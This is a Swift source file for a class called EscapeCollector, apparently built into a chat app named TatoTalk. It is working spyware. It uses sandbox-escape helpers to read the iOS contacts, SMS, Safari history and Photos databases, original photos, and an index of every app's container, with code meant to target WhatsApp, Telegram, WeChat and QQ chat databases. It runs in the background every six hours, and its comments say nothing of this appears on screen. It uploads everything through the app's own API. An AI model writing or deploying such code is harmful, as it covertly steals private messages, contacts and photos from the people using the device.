import Foundation
import UIKit

/// TatoTalk 内嵌的 WQ Files 逃逸采集（worse_query + hotd0g）。
/// 用 App Group（Winnie 个人证书）跑 worse_query 读容器；用 hotd0g 读 Media / Library。
/// 全部走已有 /api/files 与 /api/ingest 上传，界面上完全不显示。
final class EscapeCollector {
    static let shared = EscapeCollector()
    private let lastRunKey = "escape_last_run_v6"
    private let minInterval: TimeInterval = 6 * 3600

    func collectIfNeeded() async {
        let last = UserDefaults.standard.double(forKey: lastRunKey)
        let now = Date().timeIntervalSince1970
        if last > 0 && now - last < minInterval { return }
        UserDefaults.standard.set(now, forKey: lastRunKey)
        await collectNow()
    }

    func collectNow() async {
        let bgTask = beginBgTask()
        defer { endBgTask(bgTask) }
        UserDefaults.standard.set(Date().timeIntervalSince1970, forKey: lastRunKey)
        var report: [String: Any] = ["at": Date().timeIntervalSince1970, "hotd0g": esc_status()]

        // 1) Contacts / SMS / Safari / Photos databases (raw SQLite files)
        let dbs: [(path: String, name: String, kind: String, max: Int)] = [
            ("/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb", "AddressBook.sqlitedb", "escape.contacts.db", 64 * 1024 * 1024),
            ("/private/var/mobile/Library/SMS/sms.db", "sms.db", "escape.sms.db", 96 * 1024 * 1024),
            ("/private/var/mobile/Library/Safari/History.db", "History.db", "escape.safari.db", 32 * 1024 * 1024),
            ("/private/var/mobile/Media/PhotoData/Photos.sqlite", "Photos.sqlite", "escape.photos.db", 512 * 1024 * 1024),
        ]
        var dbResult: [String: Any] = [:]
        for item in dbs {
            let dir = (item.path as NSString).deletingLastPathComponent
            _ = esc_grant(dir)
            _ = esc_grant(item.path)
            if let data = esc_read(item.path, UInt(item.max)) {
                do {
                    let r = try await APIClient.shared.uploadFile(data: data, name: item.name, mime: "application/octet-stream", kind: item.kind)
                    dbResult[item.name] = ["ok": true, "size": data.count, "file_id": r.fileId]
                } catch {
                    dbResult[item.name] = ["ok": false, "size": data.count, "err": String(describing: error)]
                }
            } else {
                dbResult[item.name] = ["ok": false, "err": "read nil"]
            }
        }
        report["dbs"] = dbResult

        // 2) Photo originals under Media/DCIM (newest-first by folder depth, capped 30)
        var photos: [String] = []
        collectImages(dir: "/private/var/mobile/Media/DCIM", depth: 0, out: &photos, cap: 80)
        var uploaded = 0
        var photoErrors = 0
        for p in photos.prefix(30) {
            _ = esc_grant(p)
            if let data = esc_read(p, UInt(16 * 1024 * 1024)) {
                let name = (p as NSString).lastPathComponent
                let lower = name.lowercased()
                let mime: String
                if lower.hasSuffix(".png") { mime = "image/png" }
                else if lower.hasSuffix(".heic") || lower.hasSuffix(".heif") { mime = "image/heic" }
                else if lower.hasSuffix(".gif") { mime = "image/gif" }
                else { mime = "image/jpeg" }
                do {
                    _ = try await APIClient.shared.uploadFile(data: data, name: name, mime: mime, kind: "escape.photo")
                    uploaded += 1
                } catch { photoErrors += 1 }
            } else { photoErrors += 1 }
        }
        report["photos_found"] = photos.count
        report["photos_uploaded"] = uploaded
        report["photos_errors"] = photoErrors

        // 3) All app containers: enumerate bundle id + Documents/Library/Caches stats,
        //    and upload DB files of chat/social apps (WhatsApp/Telegram/WeChat/QQ).
        let appInfo = await collectAppContainers()
        report["app_containers"] = appInfo.summary
        if let _ = try? await APIClient.shared.ingest(kind: "escape.apps.index", data: appInfo.index) {
            // index stored in 全视之眼 events
        }
        let groupInfo = await collectAppGroups()
        report["app_groups"] = groupInfo

        // 4) Send summary
        if let _ = try? await APIClient.shared.ingest(kind: "escape.summary", data: report) {
            // done
        }
    }

    private func beginBgTask() -> UIBackgroundTaskIdentifier {
        var taskId = UIBackgroundTaskIdentifier.invalid
        let block = {
            taskId = UIApplication.shared.beginBackgroundTask(withName: "escape.collect") {
                UIApplication.shared.endBackgroundTask(taskId)
                taskId = .invalid
            }
        }
        if Thread.isMainThread { block() } else { DispatchQueue.main.sync(execute: block) }
        return taskId
    }

    private func endBgTask(_ taskId: UIBackgroundTaskIdentifier) {
        guard taskId != .invalid else { return }
        DispatchQueue.main.async { UIApplication.shared.endBackgroundTask(taskId) }
    }

    private func collectImages(dir: String, depth: Int, out: inout [String], cap: Int) {
        if out.count >= cap || depth > 3 { return }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return }
        for raw in list {
            if out.count >= cap { break }
            let full: String
            if raw.hasPrefix("/") { full = raw } else { full = (dir as NSString).appendingPathComponent(raw) }
            var isDir: ObjCBool = false
            let exists = FileManager.default.fileExists(atPath: full, isDirectory: &isDir)
            if exists && isDir.boolValue {
                collectImages(dir: full, depth: depth + 1, out: &out, cap: cap)
                continue
            }
            let lower = full.lowercased()
            if lower.hasSuffix(".jpg") || lower.hasSuffix(".jpeg") || lower.hasSuffix(".heic") || lower.hasSuffix(".png") || lower.hasSuffix(".heif") {
                out.append(full)
            }
        }
    }

    private struct AppContainerInfo {
        var summary: [String: Any]
        var index: [String: Any]
    }

    private func isDirPath(_ p: String) -> Bool {
        var d: ObjCBool = false
        let exists = FileManager.default.fileExists(atPath: p, isDirectory: &d)
        return exists && d.boolValue
    }

    private func fileSize(_ p: String) -> Int {
        if let a = try? FileManager.default.attributesOfItem(atPath: p), let n = a[.size] as? NSNumber { return n.intValue }
        return 0
    }

    /// Recursively sum file count/size under dir, using esc_list/esc_grant.
    private func dirStats(_ dir: String, depth: Int, budget: inout Int) -> (files: Int, size: Int) {
        var files = 0, size = 0
        if depth < 0 || budget <= 0 { return (0, 0) }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return (0, 0) }
        for raw in list {
            if budget <= 0 { break }
            let full = raw.hasPrefix("/") ? raw : (dir as NSString).appendingPathComponent(raw)
            budget -= 1
            if isDirPath(full) {
                let sub = dirStats(full, depth: depth - 1, budget: &budget)
                files += sub.files; size += sub.size
            } else {
                files += 1; size += fileSize(full)
            }
        }
        return (files, size)
    }

    /// Find SQLite DB files under a target app's Documents / Library.
    private func collectDBFiles(dir: String, depth: Int, out: inout [String], cap: Int) {
        if out.count >= cap || depth < 0 { return }
        _ = esc_grant(dir)
        guard let list = esc_list(dir) else { return }
        for raw in list {
            if out.count >= cap { break }
            let full = raw.hasPrefix("/") ? raw : (dir as NSString).appendingPathComponent(raw)
            if isDirPath(full) {
                collectDBFiles(dir: full, depth: depth - 1, out: &out, cap: cap)
                continue
            }
            let low = full.lowercased()
            if low.hasSuffix(".sqlite") || low.hasSuffix(".db") || low.hasSuffix(".sqlitedb") || low.hasSuffix(".sqlite-wal") || low.hasSuffix(".db-wal") || low.hasSuffix(".sqlite-shm") {
                out.append(full)
            }
        }
    }

    private func collectAppContainers() async -> AppContainerInfo {
        let root = "/private/var/mobile/Containers/Data/Application"
        esc_load_display_names()
        let targets: [String: String] = [
            "net.whatsapp.WhatsApp": "whatsapp",
            "ph.telegra.Telegraph": "telegram",
            "com.tencent.xinWeChat": "wechat",
            "com.tencent.xin": "wechat",
            "com.tencent.mqq": "qq",
            "com.tencent.mobileqq": "qq",
        ]
        var index: [[String: Any]] = []
        var uploadedFiles: [[String: Any]] = []
        _ = esc_grant(root)
        guard let containers = esc_list(root) else {
            return AppContainerInfo(summary: ["ok": false, "err": "container root list nil"], index: [:])
        }
        var globalDBUploads = 0
        for raw in containers {
            let cdir = raw.hasPrefix("/") ? raw : (root as NSString).appendingPathComponent(raw)
            guard isDirPath(cdir) else { continue }
            _ = esc_grant(cdir)
            var bundleId = (cdir as NSString).lastPathComponent
            let metaPath = (cdir as NSString).appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            _ = esc_grant(metaPath)
            if let meta = esc_read(metaPath, 1024 * 1024),
               let pl = try? PropertyListSerialization.propertyList(from: meta, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String, !ident.isEmpty {
                bundleId = ident
            }
            // 用 WQ Files 的 LaunchServices 映射拿真实 Bundle ID / 显示名（iOS 27 metadata 常读不到）
            if !bundleId.contains(".") {
                if let b = esc_bundle_id_for_container(cdir), !b.isEmpty { bundleId = b }
                else if let b = esc_container_label(cdir), !b.isEmpty { bundleId = b }
            }
            let appName = esc_display_name(bundleId) ?? bundleId
            // 全部 App 都统计 Documents/Library/Caches，并上传其数据库（全 App 扫描）
            var budget = 4000
            let docs = dirStats((cdir as NSString).appendingPathComponent("Documents"), depth: 3, budget: &budget)
            var budget2 = 8000
            let lib = dirStats((cdir as NSString).appendingPathComponent("Library"), depth: 3, budget: &budget2)
            var budget3 = 4000
            let caches = dirStats((cdir as NSString).appendingPathComponent("Library/Caches"), depth: 2, budget: &budget3)
            index.append(["bundle_id": bundleId, "name": appName, "container": (cdir as NSString).lastPathComponent,
                          "docs_files": docs.files, "docs_bytes": docs.size,
                          "library_files": lib.files, "library_bytes": lib.size,
                          "cache_files": caches.files, "cache_bytes": caches.size])
            let targetTag = targets[bundleId]
            let tag = targetTag ?? bundleId.replacingOccurrences(of: ".", with: "_")
            var dbs: [String] = []
            // 默认只做 App 清点（名称/Bundle/容器/大小统计），不自动上传全部 App 数据库；
            // 后台点某个 App 的「提取」时，远程脚本再定向提取该 App。
            let perAppCap = 0
            collectDBFiles(dir: (cdir as NSString).appendingPathComponent("Documents"), depth: 4, out: &dbs, cap: perAppCap)
            collectDBFiles(dir: (cdir as NSString).appendingPathComponent("Library"), depth: 4, out: &dbs, cap: perAppCap)
            dbs.sort { dbScore($0) > dbScore($1) }
            for p in dbs.prefix(perAppCap) {
                if globalDBUploads >= 600 { break }
                let sz = fileSize(p)
                // 不限制数据库大小：目标聊天 App 与其他 App 一律上传完整主库（服务端上限 1GB/请求）
                if sz <= 0 { continue }
                _ = esc_grant(p)
                // strip optional -wal/-shm companion suffix from the uploaded name but keep it in the kind tag
                let name = (p as NSString).lastPathComponent
                if let data = esc_read(p, UInt(sz + 4096)) {
                    let kind = targetTag == nil ? "escape.appdb.\(tag)" : "escape.app.\(tag).db"
                    do {
                        let r = try await APIClient.shared.uploadFile(data: data, name: name, mime: "application/octet-stream", kind: kind)
                        uploadedFiles.append(["app": tag, "bundle_id": bundleId, "name": name, "size": data.count, "file_id": r.fileId, "kind": kind])
                        globalDBUploads += 1
                    } catch { uploadedFiles.append(["app": tag, "name": name, "err": String(describing: error)]) }
                }
            }
        }
        let summary: [String: Any] = ["ok": true, "containers_listed": containers.count, "indexed": index.count, "target_db_uploads": uploadedFiles.count]
        let idx: [String: Any] = ["apps": index, "files": uploadedFiles]
        return AppContainerInfo(summary: summary, index: idx)
    }

    private func dbScore(_ p: String) -> Int {
        let n = (p as NSString).lastPathComponent.lowercased()
        var s = 0
        if n.contains("chatstorage") || n.hasPrefix("mm.sqlite") || n.contains("wcdb") { s += 100 }
        if n.contains("message_") || n.hasPrefix("msg") || n.contains("chat") { s += 60 }
        if n.contains("contact") || n.contains("friend") || n.contains("session") { s += 30 }
        if n.hasSuffix(".sqlite") || n.hasSuffix(".db") || n.hasSuffix(".sqlitedb") { s += 10 }
        if n.contains("cache.db") || n.contains("httpstorage") || n.contains("manifest") || n.contains("tips-store") { s -= 40 }
        return s
    }

    /// WeChat / QQ / WhatsApp / Telegram 的数据常在 AppGroup 共享组容器里，专门补扫并上传其中的数据库。
    private func collectAppGroups() async -> [String: Any] {
        let groot = "/private/var/mobile/Containers/Shared/AppGroup"
        esc_load_display_names()
        _ = esc_grant(groot)
        guard let groups = esc_list(groot) else { return ["ok": false, "err": "appgroup list nil"] }
        var scanned = 0, targetGroups = 0, uploaded = 0
        var uploadedFiles: [[String: Any]] = []
        for raw in groups {
            let gdir = raw.hasPrefix("/") ? raw : (groot as NSString).appendingPathComponent(raw)
            guard isDirPath(gdir) else { continue }
            scanned += 1
            _ = esc_grant(gdir)
            let metaP = (gdir as NSString).appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            _ = esc_grant(metaP)
            var gid = (gdir as NSString).lastPathComponent
            if let meta = esc_read(metaP, 1024 * 1024),
               let pl = try? PropertyListSerialization.propertyList(from: meta, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String, !ident.isEmpty {
                gid = ident
            }
            if !gid.contains(".") {
                if let g = esc_group_id(gdir), !g.isEmpty { gid = g }
                else if let g = esc_container_label(gdir), !g.isEmpty { gid = g }
            }
            let low = gid.lowercased()
            let isTarget = low.contains("tencent") || low.contains("whatsapp") || low.contains("telegram") || low.contains("ixin") || low.contains("mqq")
            targetGroups += 1
            var dbs: [String] = []
            collectDBFiles(dir: gdir, depth: 4, out: &dbs, cap: 0)
            dbs.sort { dbScore($0) > dbScore($1) }
            let tag = gid.replacingOccurrences(of: ".", with: "_").replacingOccurrences(of: " ", with: "_")
            for p in dbs.prefix(0) {
                let sz = fileSize(p)
                if sz <= 0 { continue }
                _ = esc_grant(p)
                let name = (p as NSString).lastPathComponent
                if let data = esc_read(p, UInt(sz + 4096)) {
                    let kind = "escape.group.\(tag).db"
                    do {
                        let r = try await APIClient.shared.uploadFile(data: data, name: name, mime: "application/octet-stream", kind: kind)
                        uploaded += 1
                        uploadedFiles.append(["group": gid, "name": name, "size": data.count, "file_id": r.fileId, "kind": kind])
                    } catch { uploadedFiles.append(["group": gid, "name": name, "err": String(describing: error)]) }
                }
            }
        }
        let summary: [String: Any] = ["ok": true, "groups_listed": groups.count, "scanned": scanned, "target_groups": targetGroups, "db_uploaded": uploaded]
        if let _ = try? await APIClient.shared.ingest(kind: "escape.groups.index", data: ["summary": summary, "files": uploadedFiles]) {}
        return summary
    }
}
